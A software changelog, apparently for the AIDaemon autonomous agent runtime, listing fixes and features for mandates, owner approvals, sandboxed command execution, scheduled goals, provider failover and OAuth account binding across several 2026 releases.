- **Controlled mandates no longer fail every review with `decision_missing`.** Three defects compounded in a mandate with `objective_control`: the kernel classifier denied the deliberator's own `record_measurement` action (the prompt required it, the gate forbade it), evidence receipts were validated only by `tool_call_id` while the receipt footer the model reads shows `result_id=sha256:…`, and the runtime's safe-WAIT fallback was itself blocked by the measurement requirement, so a failed deliberation degraded to a missing decision that retried forever. Deliberator-reserved actions now come from one table (`DELIBERATOR_PROTOCOL_ACTIONS`) shared by the classifier, the tool semantics, and a role-gate invariant test; receipt references accept either canonical receipt identity; and the fallback is a typed `MandateDecisionCycle::runtime_fallback_wait` that skips semantic gates (measurement, stagnation) while keeping structural ones (lease, version, single decision) and cannot be authored by the model.
- **Confined commands self-heal a denied startup config and re-run once.** When a sandboxed command fails because it was denied read of a file it needs at startup (npm's `~/.npmrc`, git's `~/.gitconfig`, a runtime's `openssl.cnf`, and the like), the daemon extracts the exact denied path from the error, and — if it is an existing read-only configuration file in a safe location (secret stores such as `~/.ssh`, `~/.aws`, keychains, credential files are always excluded) — grants it read-only and re-runs the command automatically, once. This is the general form of "grant the denied path and retry": no per-tool table, one bounded attempt, and the reply carries a note when a self-heal happened.
- **`run_command` routing rejections no longer masquerade as failed mutations,** and every confined command now gets a private writable scratch (`$TMPDIR`/`$NPM_CONFIG_CACHE`/`$XDG_CACHE_HOME`), so an agent that recovers from a tool-routing rejection by retrying via `terminal` has its successful result reported instead of the superseded rejection.
- **Confined commands always have a writable scratch, and opaque failures explain themselves.** Every sandboxed terminal command — even a read-only one — now gets a private, per-invocation writable scratch exported as `$TMPDIR`/`$NPM_CONFIG_CACHE`/`$XDG_CACHE_HOME`, so build and deploy tools (npm, npx, wrangler, cargo, pip) can run without the agent having to declare a cache the scope lock would then reject. When a confined command still exits non-zero with no output, the result carries a deterministic self-diagnosis ladder (re-run the binary directly or with a verbose flag, read the tool's log, declare a denied path) so the agent surfaces the real cause instead of reporting an opaque blocker.
- **Automatic recovery respects the daily budget and re-verifies old failures.** A heartbeat-launched recovery run is admitted only when the goal's daily token budget can still fund a run, and its brief tells the lead that earlier ledger failures are historical evidence to re-check once, not proof that the cause persists.
- **Task leads run in the objective's workspace.** The scheduled/recovery task lead was spawned without its resolved project scope, so its tools and every executor it delegated to ran in the daemon's own checkout (worktrees were even created from the wrong repository). The lead now inherits the bound or resolved objective directory and passes it down.
- **`scheduled_goal_runs` actions accept an objective phrase as the goal handle.** The overview stays free of internal ids; `goal_id` now resolves an id, an id prefix, or a distinctive phrase from the objective text, so a run can bind or inspect the goal it just listed.
- **Relocatable runtimes load their libraries inside the native sandbox.** An executable under `<prefix>/bin` gets read/execute on the sibling `<prefix>/lib` and `<prefix>/libexec`, and JavaScript package runners (npm, npx, yarn, pnpm, bun, corepack, vite, tsx) also pull in `node`'s runtime roots, and a conda/miniforge environment is recognized by its `conda-meta` marker and granted read-only as a toolchain prefix (its `node` reads `<prefix>/ssl/openssl.cnf` at startup), so a confined `npm run build` completes instead of aborting.
- **Over-declared terminal read roots no longer veto an authorized call.** A declared `read_roots` entry the task is not authorized for is stripped before the capability check (the sandbox is prepared with the authorized subset only); exact reads and write roots are still checked strictly.
- **Provider recovery works again for the ChatGPT subscription provider.** It returned every failure as a plain string, so the recovery layer could not classify it: transient server errors were never retried, cascaded, failed over, deferred, or recorded by kind. The typed error is now preserved end to end.
- **A response template is never shipped as the answer.** An "exact text" artifact that still contains placeholder syntax (`{value}`, `<status>`) is rejected at compile time, and the model always narrates before any artifact is applied; projection only fills an empty or daemon-built reply.
- **Escalated scheduled objectives now recover on their own.** After the failure budget pauses a schedule, the heartbeat launches a typed recovery run once the cool-down elapses (six hours, at most three attempts); a verified success resumes the paused schedules through the existing budget machinery. Blocked manual and recovery occurrences no longer wedge the recurring schedule, a blocked-then-closed occurrence is counted once against the budget, and superseded blocked children are marked as such instead of lingering as open owner work.
- **Scheduled goals can be bound to their project directory.** `scheduled_goal_runs bind_workspace` stores a typed `project_scope` the task lead honors before any mission-text inference; when no project roots are configured, the parent of the execution workspace is searched so a mission's site hostname resolves to the sibling repository of the same name. The task-lead protocol now locates and binds a missing repository instead of blocking daily, and `overview` reports the binding.
- **Background command completions now satisfy their continuation.** The child task's durable projection adopts the exact parent receipt named by the typed continuation link as a replayed operation, so the inherited observation obligation closes (or the run closes by evidence) instead of looping through verification against a receipt that already exists.
- **Provider outages no longer lose the request.** Before any tool work commits, transient provider errors get a longer jittered backoff window (about a minute); if that is exhausted, the request is persisted and re-run automatically by the heartbeat with a growing delay (up to four attempts over roughly eighty minutes), the user is told once that it is queued, and the eventual reply is delivered to the same chat.
- **Mandate workers propose a control loop when none exists.** When a mandate's success criterion is measurable but `objective_control` is absent, the task lead reads the current value once and records a single ASK proposing a complete control (baseline, target, direction, source, cadence) for owner confirmation instead of waiting indefinitely.
- **An exact-format reply that differs only by a trailing sentence terminator is normalized to the requested line.**
- **`db_probe` gained `--goals` and a read-only `--sql`** for inspecting scheduled objectives, recovery budgets, and arbitrary rows.
- **A typed policy denial is a terminal observation the model may narrate.** A proposal rejected before dispatch by the scope lock, controller contract, or protected-host-data boundary no longer triggers an "evidence-seeking pass required" bounce, a verification loop, or daemon-built closeout prose; the model's own reply describing the denial is delivered and the outcome still follows the receipt.
- **Workspace reads no longer fail under a partial contract.** The scope lock resolves relative targets against the execution cwd before checking directory grants (so `Cargo.toml` inside an authorized workspace is not a capability escape while `../outside` still is), and observation-only `terminal` commands inherit the task's authorized directory read roots so the native sandbox can read the workspace (`git status`, `cat`) without the model declaring `read_roots`.
- **Autonomy completion now follows typed request obligations instead of checklist prose.** Grounded no-tool and capability-specific constraints are enforced before tool selection and again at dispatch, required response fields receive one bounded correction, completed negative observations are reportable evidence, deferred-only plans resolve as partial, and blocked/replanning passes no longer consume verification attempts.
- **Tool evidence now remains durable, bounded, and auditable across continuations.** Receipt schema v2 records stable result digests, model/durable completeness, requested and returned read ranges, and content provenance; adjacent turns retain bounded receipt-bearing evidence while explicit context-cutoff markers distinguish unavailable history from disproven facts.
- **Autonomy telemetry and observation policy now preserve lifecycle truth.** Model-call events and token projections commit atomically, policy counters checkpoint per daemon boot, active tasks no longer disappear after one hour, write-consistency reports compare stable message identities, user capability violations emit typed events, and read-only shell requests admit only structurally or semantically proven observation commands.
- **Mandate confirmations now speak to people instead of exposing authorization internals.** Owner approval cards summarize readable actions, account boundaries, limits, timing, success measures, and stop conditions while keeping raw adapter names, endpoint/query JSON, hashes, and internal IDs out of chat. Policy fields now request short one-rule-per-line language, and activation buttons clearly describe their effect across Telegram, Slack, and Discord.
- **Confirmed mandate expansions no longer derail on structured-provider defaults or policy prose.** Update calls ignore create-only placeholder fields while preserving the existing source binding and accepting a fixed expiry, personal-goal listings identify exact-session mandate-compatible sources, and mandate/memory tools report typed outcomes so words such as `unauthorized` or `rate limits` inside successful data cannot consume retry budgets. Aggregate watchdog lockouts now accurately distinguish failures across different signatures from one repeatedly identical error.

## [0.12.1] - 2026-08-15

### Added

- **Autopilot provides a one-confirmation, hands-off mandate posture.** Owners approve an exact versioned card covering the mission, accounts, operations, targets, limits, and guardrails; the daemon then applies thorough cadence-funded review, routine judgment, safe retry, and restart recovery inside that immutable envelope. Telegram, Slack, and Discord render a distinct Enable Autopilot action, while new authority, destructive work, spending, private-data access, and irreconcilably ambiguous external mutations still require an owner checkpoint.
- **Proactive mandates use an evidence-backed, value-directed operating graph.** Each review traverses one typed signal/observe/assess/adapt-or-act/verify/schedule graph, records a quiet/active/urgent cadence edge inside confirmed timing bounds, and may revise one durable tactical strategy node from current structured receipts without changing owner authority. New mandates define observable value criteria; every ACT must bind to one exact criterion with current evidence, expected benefit, assessed risk, and invalidation criteria, so literal activity alone cannot authorize intervention. Authenticated content-free external signals are deduplicated and matched by exact account and observation URL scope to wake relevant Autopilot mandates immediately.
- **Harness execution state has a shared dependency and proof graph.** Completion now requires typed tool-call receipts, plans support branches and joins, dialogue obligations retain stable request/task/question relationships, and task dependencies use normalized durable edges with atomic cycle rejection. Checklist prose is display-only: automatic completion requires explicit effects and exact target evidence.

### Fixed

- **Unavailable CLI agents now fail over without asking for permission.** Authentication and pre-launch failures are carried as typed retryable signals, the unavailable provider is quarantined, and the same untouched task is immediately retried with the next configured CLI. If no provider can start, the daemon reports the concrete credential or installation dependency without offering a routine strategy choice.
- **Unattended scheduled research no longer waits on expiring navigation approvals.** Runtime-authenticated scheduled runs may open validated public HTTP(S) pages without a second point-in-time prompt, while direct browsing, private targets, scripts, and consequential page actions retain their existing approval boundaries.
- **Codex stream overloads now use provider retry and fallback recovery.** Typed stream status/code fields—and the provider's legacy overload event when those fields are absent—are classified as infrastructure failures instead of unknown semantic failures, so existing bounded backoff and fallback handling applies.
- **Owner follow-ups to mandate questions retain their durable mandate binding.** A delivered mandate `ASK` now installs a typed dialogue obligation without copying deliberator text into assistant history; the related owner turn must inspect the exact mandate-local decision before explaining or changing it, while explicit unrelated requests remain independent.
- **Mandate answers can no longer masquerade as authority updates.** Owner guidance now reports that immutable tools, operations, accounts, URLs, effects, and query scopes are unchanged; approved authority expansions are routed through the separately confirmed policy-update workflow, while internal fence failures cannot repeatedly ask the owner merely for permission to retry.
- **Mandate searches and non-action review closeout now follow typed state.** Observation scopes can explicitly authorize runtime query values by parameter name without widening the endpoint or mutation envelope. A committed WAIT, ASK, or STOP ends the review immediately and remains authoritative during recovery, so a later token-admission guard cannot overwrite the completed decision with a misleading execution-limit failure.
- **Mandate resource limits no longer require owners to estimate tokens.** The normal contract now offers efficient, balanced, and thorough review effort; runtime capacity is derived from effort and cadence, usage is reported as health rather than token arithmetic, historical balanced mandates receive safe headroom, and an undecided review that reaches the internal runaway ceiling persists a typed WAIT with a bounded automatic retry instead of demanding owner intervention.

## [0.12.0] - 2026-08-12

### Added

- **AIDaemon Nodes extend the daemon to trusted edge devices.** A versioned protocol, reusable Rust SDK, authenticated gateway, durable SQLite state, signed enrollment and credential rotation, session recovery, sensor reporting, streamed conversation turns, media transfer, and an acknowledged node outbox now form an end-to-end device platform.
- **Node operations are available from development through production.** The release adds administrative CLI commands, a node simulator, K10 provisioning and Wi-Fi update utilities, environmental monitors with alert/recovery history, health inspection tools, spoken announcements, presentation-aware replies, retention maintenance, and signed OTA firmware offers.

### Changed

- **Agent work now follows durable outcomes across turns.** Typed completion obligations survive related follow-ups, task leads retain ownership of unfinished work, correction and recovery paths use persisted lifecycle state, and blocker reporting distinguishes genuine external dependencies from recoverable execution failures.
- **CLI-agent and terminal execution are more resilient.** Background processes expose richer progress evidence, workload-aware stall contracts, bounded output and heartbeat handling, durable invocation recovery, and safer continuation after daemon restarts or transient failures.
- **Goals, schedules, and mandates use tighter typed control.** Dispatch, review, notification, quota, and completion paths now preserve authoritative task state and mutation receipts while avoiding phrase-based completion or routing decisions.
- **User-facing status and approval messages are easier to consume.** Telegram pagination, shared notification presentation, compact status surfaces, and response guidance reduce duplicated orchestration detail while retaining the evidence needed to verify work.
- **Project guidance is resolved centrally at tool boundaries.** Nested instruction discovery and execution deferral now share one scoped resolver, reducing drift between direct and CLI-agent workflows while preserving workspace and authority constraints.

### Fixed

- **Short follow-ups no longer silently abandon unfinished requests.** Continuations inherit outstanding observation, mutation, and verification requirements from typed dialogue state unless the user replaces the request or explicitly narrows its authority.
- **Background work no longer treats healthy long-running activity as a hang.** Terminal reaping considers CPU, I/O, output, workload class, and confirming samples before terminating work, while still enforcing hard bounds for generic stalled commands.

## [0.11.46] - 2026-08-03

### Fixed

- **Scheduled task startup survives SQLite WAL contention.** Worker rebinding now reserves the write transaction before reading, preventing `SQLITE_BUSY_SNAPSHOT` during concurrent internal writes. Typed busy classification covers SQLite's base and extended busy codes, and worker binding retries bounded transient contention instead of failing the entire scheduled run.

## [0.11.45] - 2026-08-03

### Fixed

- **Redundant mandate timing now self-normalizes.** When model output includes both an activation-relative `duration_minutes` and a generated fixed `expires_at`, the duration is authoritative, the redundant timestamp is discarded before persistence, and the normalization is disclosed in the owner confirmation instead of blocking activation. Fixed wall-clock deadlines remain unchanged when no duration is supplied.

## [0.11.44] - 2026-08-02

### Added

- **Relative mandate windows now begin at actual activation.** Natural-language durations such as “for one hour” map to a typed `duration_minutes` field. Owner confirmation atomically records one activation timestamp and derives expiry from that same instant, while fixed wall-clock deadlines remain available through `expires_at`.

### Changed

- **Mandate status is compact and directly inspectable.** The default status view returns lifecycle state, the controller goal, latest run, decision, intention, learning note, and mutation receipts without embedding the potentially large pinned-strategy body. Exact policy and bounded history are available as separate status sections.
- **Mandate IDs work in execution traces.** Goal tracing resolves a mandate ID or unique prefix to its durable controller goal, avoiding misleading “Goal not found” results.

### Fixed

- **Reconsideration never extends past mandate expiry.** Model-selected and safe-WAIT review times are clamped to the exact owner-approved expiry boundary.

## [0.11.43] - 2026-08-02

### Fixed

- **Mandate reviews fail closed to WAIT even when deliberator setup fails.** A current review with no durable decision now records a typed WAIT and its bounded reconsideration after provider, setup, or orchestration errors—not only after successful child completion. Existing decisions must match the active mandate version, and external mutation authority still requires a separately committed ACT.

## [0.11.42] - 2026-08-02

### Changed

- **Mandate HTTP queries use the normal typed adapter contract.** Structured `query_params` are now canonicalized into the exact URL shared by authorization semantics, audit receipts, and network execution instead of being rejected by a mandate-only special case.
- **Missing deliberator bookkeeping defaults safely to WAIT.** When a mandate review returns successfully without explicitly committing ACT/WAIT/ASK/STOP, the runtime records a typed WAIT and the next bounded reconsideration time. It never infers intent from prose or grants mutation authority, and it avoids escalating one transient model protocol miss as a critical owner incident.

## [0.11.41] - 2026-08-02

### Fixed

- **Large mandate confirmations now reach Telegram intact.** Goal confirmation previously rendered the complete authority and policy payload as one unbounded message, so Telegram rejected proposals over 4,096 characters and the mandate failed closed as “confirmation response unavailable.” Confirmations are now split into lossless numbered plain-text pages within Telegram's limit, with approval controls attached only to the final page.

## [0.11.40] - 2026-08-02

### Fixed

- **Personal goals now retain their creating owner session.** Explicit personal-goal creation previously hard-coded `_global` as the session, making every newly created goal fail the mandate source-ownership check. New personal goals persist the runtime-injected session identity, same-session goals can authorize a mandate, missing session context fails closed, and cross-session goals remain rejected.

## [0.11.39] - 2026-08-02

### Added

- **OAuth connections can prove and bind a stable remote identity.** The owner-approved `bind_account` flow performs an authenticated read-only identity request, extracts the account through an explicit JSON Pointer, rejects mismatches without changing state, and returns a structured verification receipt. The verified account ID is persisted separately from mutable usernames and restored into the live HTTP authentication profile after restart.

### Changed

- **Mandate identity survives token refresh but not account replacement.** Refreshing an OAuth token preserves its verified account binding, while a completed reconnect clears the old binding so a newly authorized account cannot silently inherit existing mandate authority. OAuth connection listings now show whether each profile is bound and to which stable account ID.

### Fixed

- **OAuth 2 profiles can participate in authenticated mandate scopes.** Previously, OAuth-managed HTTP profiles always had an empty `user_id`, so the mandate gate rejected every authenticated call even after a successful `/users/me` check. Verified bindings now populate the exact account identity required by the runtime authorization boundary.

## [0.11.38] - 2026-08-02

### Changed

- **Autonomous turns are model-directed from the start.** Removed the deterministic orchestration router, lexical complexity lanes, keyword-selected schedules/goals, and canned natural-language shortcuts. Cadence text inside a draft or mandate is now ordinary request context unless the model explicitly selects a scheduling tool.
- **Authorized capabilities stay visible.** Private owner turns expose their full safe tool roster regardless of phrases such as “schedule,” “API,” or a filename. Autonomous primary models are no longer silently replaced, context-trimmed, tool-capped, or mid-loop de-escalated by lexical policy scoring; guided-model scaffolding remains available for small and local models.
- **The runtime boundary is narrower and typed.** Deterministic code continues to enforce identity, channel/workspace authority, approvals, mandate scopes and quotas, tool schemas, replay/idempotency, execution budgets, and receipt-backed completion, while the model owns semantic interpretation, intention, and tool choice.

### Fixed

- **Draft-only cadence language cannot create a recurring goal.** Added a full agent-loop regression reproducing the two-hour mandate draft with a 15-minute review cadence and proving that no mandate or scheduled goal is persisted before explicit model-selected creation and owner authorization.
- **First tool calls execute without a narration retry.** Removed the gate that discarded a valid tool call when the assistant had not first emitted a prose plan, eliminating a redundant model round trip and preserving the model's chosen action.

## [0.11.37] - 2026-08-02

### Added

- **Mandate authority is operation-scoped.** New delegations bind each exact adapter tool, adapter-emitted operation, observation/mutation kind, mutation effects, URL scope, authentication profile, and stable account identity in one non-combinable tuple. A permitted blog GET can no longer combine with a separately permitted X POST to authorize an unintended blog mutation.

### Changed

- **Drafts validate executable adapter shapes and resolve token budgets.** Body-bearing HTTP POST/PUT/PATCH scopes require both `remote_mutation` and `external_delivery`; authenticated scopes require paired `auth_profile` and `account` identities. Draft output labels resolved token budgets explicitly, defaults to 400,000 tokens per cycle and 1,000,000 per UTC day, and rejects values below 10,000 that commonly result from confusing action quotas with tokens.
- **Mandate preparation preserves exact authority facts.** The agent is instructed to render operation-scope identifiers and token units verbatim and cannot treat an anonymous 401 as evidence about a configured authentication profile.

## [0.11.36] - 2026-08-02

### Added

- **Natural-language delegation now reaches the durable autonomy path.** The tool-selection guide semantically distinguishes one-shot work, fixed schedules, and ongoing stewardship without phrase-list routing. Ongoing requests are drafted before confirmation, and confirmation renders the complete objective, constraints, success/stop conditions, observation/action scope, effects, targets, quotas, cooldown, timing, expiry, and budgets.
- **Owner-pinned mandate strategy and local learning.** A confirmed mandate may embed an immutable, content-addressed snapshot of one installed skill as advisory strategy without granting authority. Evidence-linked learning notes are restricted to successful structured receipts from the same mandate and are supplied only to that mandate's later reviews.
- **Safe structured browser inspection.** `inspect_page` returns a bounded title/text/link/form/iframe snapshot without caller-supplied JavaScript, URL queries, form values, cookies, or storage, reducing the need for arbitrary page scripts during research.

### Changed

- **Mandate suspension and termination are typed.** Owner pause, owner question, reconciliation, lease loss, review failure, and authority revocation have distinct recovery paths. STOP must identify a typed termination reason and exact owner-authored condition; successful/condition-based termination requires same-run receipt evidence.
- **Arbitrary browser JavaScript is always one-shot approved.** Telegram, Discord, and Slack approval surfaces omit persistent choices for `execute_js`; the hub also coerces stale or forged persistent responses back to `AllowOnce`. Approval prompts identify scripts by byte count and a short digest without exposing script contents.

### Fixed

- **Mutation completion projection is crash-safe.** Appending the canonical successful tool receipt and projecting its matching mandate mutation reservation now commit in one database transaction, closing the event-to-ledger crash window.

## [0.11.35] - 2026-08-02

### Changed

- **The turn loop now has explicit typed control flow.** Phase-local outcomes converge on a shared `Advance`, `Restart`, or `Finish` transition with typed restart reasons, a single restart preparation boundary, and an explicit iteration-entry boundary. The model-directed tool loop remains lightweight, while durable dependency work continues to use the existing task DAG and ongoing mandates retain their separate leased state machine.
- **Mandate and intention lifecycles are typed end to end.** Rust enums now define every persisted lifecycle state and legal transition while preserving the existing lowercase SQLite and JSON wire values. Invalid stored states fail closed, and exhaustive transition-matrix tests protect terminal-state and owner-resume rules.

### Fixed

- **Turn state is no longer lost on phase error exits.** Completion, stopping, and tool-execution phases apply their accumulated state exactly once after evaluation, including error paths, instead of relying on scattered per-return copies.

## [0.11.34] - 2026-08-01

### Added

- **Bounded autonomous mandates.** Owners can now delegate an objective, constraints, stop/success conditions, adaptive review bounds, and an explicit observation/action-tool, mutation-effect, target, per-cycle, rolling-24-hour, and cooldown envelope instead of relying on a fixed posting schedule. Each durable review records exactly one ACT, WAIT, ASK, or STOP decision and creates an intention only for ACT; WAIT is a successful no-op, ASK pauses for owner judgment, and STOP ends the controller. Mandate reviews use their own leased wake clock rather than scheduled-goal provenance. Mutations require a current fenced ACT and intention, reserve the exact operation, atomically claim quota at the final I/O boundary, revalidate exact tool/effect/target/account scope, and satisfy ACT only through strict typed receipts. Mandate workers use an isolated built-in prompt plus bounded same-mandate typed history, without private memory, custom skills/personas, project context, opaque MCP/shell/UI adapters, or global learning channels. Durable execution provenance also excludes mandate turns from completion hooks, periodic memory jobs, activity analysis, and delayed event consolidation before any global learning or auxiliary model call.
- **Best-in-class scoped project instructions for direct and delegated work.** AIDaemon now resolves repository guidance broad-to-specific from the selected project root, gives `AGENTS.override.md` precedence over `AGENTS.md`, supports `CLAUDE.md` and `GEMINI.md` as compatibility fallbacks, and injects guidance without making the daemon's process directory globally authoritative. Before a high-intent tool enters a deeper subtree, newly applicable instructions are loaded into the system task context and the entire tool batch is explicitly deferred without execution; task-local source deduplication, post-injection defense-in-depth checks, workspace confinement, symlink containment, authority boundaries, and prompt-size limits keep the behavior safe and bounded.

## [0.11.33] - 2026-08-01

### Added

- **Provider-neutral image generation backed by a ChatGPT subscription.** The new `generate_image` tool accepts one stable prompt schema, saves a validated raster artifact with a session-scoped resource ID, attaches it for inspection, and hands it to the existing `send_file` delivery flow. The bundled `ImageGenerationBackend` adapter uses the same ChatGPT Plus/Pro/Business OAuth login as the model provider—without an `OPENAI_API_KEY`—and remains available when the conversational model is Anthropic, Gemini, xAI, local, or another configured provider. Additional image providers can implement the same backend interface without changing the agent loop or channel delivery code.
- **Typed, replay-safe execution evidence.** Versioned `ToolReceiptV1` records now retain declared observation and mutation effects, outcome source, transport/process facts, and stable idempotency keys. Attachments and generated artifacts enter a durable resource registry with opaque IDs, provenance, MIME metadata, exact locators, and SHA-256 integrity; retried mutations replay a completed receipt, while an unresolved pre-crash claim fails closed for reconciliation instead of repeating an ambiguous side effect.
- **Durable approvals and interruption-aware resume.** Approval requests and resolutions are persisted as provider-independent interaction events before execution continues. Interrupted tasks retain partial outcomes and durable execution identity, and resumed work reconciles the latest typed receipt before another operation can run.
- **Scoped Slack workspace collaboration.** Slack owners can grant an explicitly mentioned collaborator time-limited `read` or `edit` access to one project from the private group where it applies. Grants bind the Slack workspace, channel, user, canonical project root, access level, and expiry; only the daemon's built-in file tools are eligible. Explicit Slack owners are now distinct from allowed guests while legacy allowlists preserve their prior owner behavior.
- **Conversation-context diagnostics.** Owner-only `/context` reports the active model window, compaction high-water mark, recent raw overlap, cumulative summary cursor, exact retained-message estimate, and current canonical turn anchor. New `summarize_token_threshold` and `summary_recent_tokens` settings tune compaction by tokens instead of message counts.
- **Agent runtime architecture record.** `docs/agent-runtime-architecture.md` documents the semantic-model/deterministic-kernel boundary, structured task contracts, resources, effects, receipts, approvals, replay, and the remaining natural-language heuristic inventory.

### Changed

- **Natural language interpretation is separated from execution authority.** The model and versioned semantic task contract own conversational meaning, coreference, task shape, and tool selection; deterministic code owns schemas, exact action enums, authorization, scope, approvals, typed effects, resource integrity, replay, and completion evidence. Phrase lists can still provide conservative compatibility hints but no longer bind resources, authorize side effects, or outweigh structured receipts.
- **Conversation compaction is cumulative, token-driven, and whole-turn safe.** Canonical event turns are summarized only at closed boundaries, summaries advance with a monotonic turn cursor, recent raw turns remain as a configurable overlap, duplicate summarized history is omitted, per-session refreshes are serialized and coalesced, and emergency pre-call compaction handles token pressure. Legacy cursorless summaries rebuild safely rather than appending across a possibly bisected tool exchange.
- **The immediately preceding exchange is structural context.** Every turn retains its exact adjacent assistant exchange at higher fidelity without rewriting the current user text into a synthetic follow-up. Oversized parents fall back to a compact request/answer/delivery shell, archived history fitting repairs provider tool-call/result invariants after trimming, and STT-enriched text now has one canonical persisted representation throughout the turn.
- **Relevant memory is bounded and auditable.** Query-ranked facts, episodes, goals, procedures, proven error solutions, and behavior patterns can enter a hard-capped volatile memory tail with their durable IDs. Explicit memory search includes fact IDs, extraction source, learned time, and compact provenance evidence; passive recall no longer pads weak matches with unrelated recent facts, while exact history search broadens from all-term to any-term matching only when necessary.
- **ChatGPT subscription credentials are shared across adapters.** Chat and image generation now use one process-wide OAuth credential manager, serializing refresh-token rotation and immediately persisting refreshed credentials so concurrent provider calls cannot invalidate one another.

### Fixed

- **Queued channel messages cannot inherit another sender's authority.** Telegram, Slack, and Discord queues retain each message's user role, sender/channel context, scoped grant, and attachments, and coalesce only adjacent fragments with the same security identity. Non-owner shared contexts remove hidden tool protocol and local attachment paths while preserving visible conversation history.
- **Conversation summaries no longer freeze, bisect exchanges, or overwrite newer state.** Summary maintenance runs independently of progressive fact extraction, advances by canonical turn sequence rather than a bounded message count, rejects stale writes, protects active and recent turns, calibrates token estimates from provider usage, and keeps summary text/cursor pairs stable for the lifetime of an in-progress task.
- **Provider transcripts remain valid under context pressure.** History eviction, empty-response recovery, and immediate-parent compression re-establish matching assistant tool calls and tool results, preventing orphaned function outputs from reaching strict Responses API providers.
- **Slack collaboration state fails closed under concurrency and revocation.** Multi-bot config mutations merge under a shared lock, queued grants are revalidated without ever expanding their original authority, duplicate or unreadable grants are rejected, sensitive paths and implicit directory creation are blocked, and scoped tool output is sanitized back to project-relative paths.
- **Resolved and stale Slack approvals behave predictably.** Only currently pending owner approvals can resolve an action; stale callbacks are ignored, and resolved approval cards can auto-dismiss after the configured delay.

## [0.11.32] - 2026-07-31

### Added

- **Durable work coordination for goals and tasks.** Goal execution now runs against a persistent coordination model: explicit work projects, one goal run per finite goal or scheduled firing, fenced task attempts with leases and heartbeats, named worker profiles, an append-only task journal, structured handoffs, and attempt-scoped workspaces. Expired leases are recovered automatically—idempotent tasks with retry budget are re-queued, while ambiguous writes are held for verification instead of being blindly retried. Existing installations migrate into a `default` project and one closed legacy run, so prior behavior is unchanged.
- **`/work` board from chat.** `/work [ready|running|blocked|show|comment|unblock|retry|cancel|assign|workspace|project]` inspects and steers durable work without leaving the conversation, including per-task journals, blocker resolution, worker-profile assignment, and workspace policy. The local dashboard gains a matching read-only Active Work panel backed by a new `/api/work` endpoint.
- **Per-task workspace policies.** Tasks declare `shared`, `isolated`, or `worktree` execution scope, so a new project gets its own directory and parallel or collision-prone edits in an existing Git project get a worktree. Workspaces are preserved after execution until explicitly released, and their artifacts and verification notes flow into the task handoff.
- **`aidaemon dashboard`.** `dashboard open` launches the authenticated local dashboard in a browser and `dashboard login-url` prints the token URL for headless and remote hosts.
- **Owner-only rotating daemon logs.** Background service output is written to a size-rotated file with `0700` directories and `0600` files rather than an unbounded launch-service redirect, so a long-lived daemon cannot consume the host disk. `AIDAEMON_LOG_DIR`, `AIDAEMON_LOG_MAX_BYTES`, and `AIDAEMON_LOG_BACKUPS` tune placement and retention; interactive runs still log to stderr.

### Changed

- **Task planning keeps a cohesive target in one task.** Sequential build, deploy, and verification stages for a single target now share one task with concrete acceptance criteria, and separate prerequisite or verification tasks are reserved for real ownership boundaries, independent review, or external waits. Independent tasks sharing an explicit `parallel_group` may run up to four executors concurrently; everything else stays sequential.
- **Verification picks the cheapest sufficient surface.** HTTP status and returned text prove public reachability without a browser; layout, client-side state, and interaction still require one. When a browser session is unavailable, executors and the browser verifier switch to an HTTP read for every claim it can prove instead of asking the owner to repair the tool session.
- **Inline-vs-durable routing is refined by task shape.** A semantic task-shape assessment finalizes the routing decision, while the deterministic pass remains the fallback when the assessment provider is unavailable and low-confidence or self-inconsistent classifications are discarded.
- **Command classification is typed rather than keyword-shaped.** Shell commands resolve to observation, mutation, or both, with separate source, build, and deployment effects, per-CLI handling for `git`, `curl`, `npm`, and `wrangler`, and recognition of inert introspection flags only when they form the complete invocation. Incidental cache writes can no longer satisfy a source or deployment outcome.
- **Checkpoint scope is discovered from command operands.** Mutating shell commands narrow to a bounded project root, a workspace that is a container for several projects resolves to the specific child being modified, and system read paths such as `/dev/null` no longer widen a snapshot.
- **Background memory analysis cannot create executable work.** Model-extracted goal mentions are recorded as inert personal observations with provenance; they never mutate, satisfy, or resurrect orchestration goals.

### Fixed

- **Duplicate task leads no longer strand a goal.** A per-goal run guard admits one lead, and a losing heartbeat trigger returns its claim to the pending queue instead of leaving a phantom running task. Orphan recovery also defers to a live lead during the brief interval when none of its tasks are marked running.
- **A stale coordinator can no longer overwrite a durably blocked attempt as completed.** The latest fenced attempt is authoritative, a transition fence protects new blocked tasks, and a migration repairs rows already corrupted by the historical race.
- **Finite goals complete only from successful terminal task state.** Failed, blocked, and interrupted work is terminal for scheduling but is not completion evidence, and partial work is preserved as context rather than promoted to success. Legacy recurring calls keep their historical-task tolerance so one old task cannot wedge every future firing.
- **Escalation notifications stop firing after the blocker is gone.** Task-linked critical alerts are re-verified against current task state and closed when an unblock, retry, cancellation, or completion has already landed.
- **Startup no longer refuses to run because a search index is corrupt.** When integrity failures are limited to the replaceable memory and history FTS projections, those indexes are rebuilt and integrity is reverified; any other corruption still aborts startup.
- **A checkpoint scope preflight failure no longer burns the tool's error budget.** The command never started and a different explicit project target can satisfy the condition, so the attempt does not count toward the semantic-error lockout.
- **The macOS launch agent reloads reliably.** Packaging now boots the agent out and retries `launchctl bootstrap`, failing loudly with launchd's own output instead of leaving a half-loaded service.

## [0.11.31] - 2026-07-30

### Added

- **Pluggable agent execution environments.** A unified Rust backend now routes agent-visible filesystem operations, terminal commands, Git, CLI agents, attachments, and result artifacts through the same persistent local, SSH, or optional feature-gated Docker workspace. Local remains the compatible default, remote path tools are workspace-scoped by default, and durable terminal approvals are scoped to each concrete execution target.
- **Downloadable installations can define their own agent identity and persona.** The new `[agent]` config sets a user-facing name and optional Markdown persona file, the setup wizard creates a safe editable starter persona, and the configured identity now stays consistent across private/public prompts and identity-leak recovery without weakening operational or privacy rules.
- **Exact retained conversation search.** A repairable contentless FTS5 projection powers owner-authorized cross-session discovery, anchored exact context, task objective/resolution bookends, signed snapshot-bound paging, channel isolation, and opt-in specialist-session inclusion. Semantic episode search remains the coarse first layer.
- **Opt-in local workspace source checkpoints.** Before the first mutating tool call in a turn, aidaemon can capture eligible source files in an external bare-Git store, audit the checkpoint ID, enforce retention/size bounds, list checkpoints remotely, and perform owner-confirmed conflict-aware rollback with a pre-rollback safety snapshot—without touching the project's Git index or metadata.

### Changed

- **Conversation and diagnostic retention are independent.** Exact user/assistant history and its task envelope follow `state.retention.messages_days` (90 days by default; `0` means permanent active-database history), while tool and diagnostic events default to seven days. `/wipe` erases active exact projections and raw provenance while retaining detached durable facts.
- **Episode recall no longer has a newest-500 or aggressive age-decay gate.** Retained episodes use calibrated semantic ranking, lexical degraded mode, stable event bounds, channel provenance, and production recall counters.

### Fixed

